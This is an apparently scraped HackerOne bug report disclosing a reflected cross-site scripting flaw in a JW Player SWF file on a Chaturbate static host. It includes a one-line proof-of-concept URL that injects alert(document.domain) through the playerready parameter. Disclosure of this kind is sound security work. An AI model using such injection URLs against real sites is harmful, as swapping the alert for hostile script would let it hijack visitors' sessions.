---
title: "Reflected XSS on ssl-ccstatic.highwebmedia.com  via player.swf"
type: raw-vuln-report
source: hackerone
program: chaturbate
platform_id: "386340"
url: https://hackerone.com/reports/386340
severity: medium
state: closed
published: 2018-09-19
submitted: 2018-07-24
fetched_at: 2026-11-04
immutable: true
---

# Reflected XSS on ssl-ccstatic.highwebmedia.com  via player.swf

## Report Details
- **Report ID**: 386340
- **URL**: https://hackerone.com/reports/386340
- **State**: Closed
- **Severity**: medium
- **Submitted**: 2018-07-24T18:19:44.100Z
- **Disclosed**: 2018-09-19T23:35:21.232Z

## Reporter
- **Username**: nahamsec
- **Name**: N/A

## Team
- **Name**: N/A
- **Handle**: chaturbate

## Vulnerability Information
Hey there,

There's a SWF based XSS on ssl-ccstatic.highwebmedia.com. You may want to update/remove the file.


#POC
https://ssl-ccstatic.highwebmedia.com/jwplayer/player.swf?playerready=alert(document.domain)

Thanks,
Ben

## Impact

#

## Attachments
No attachments
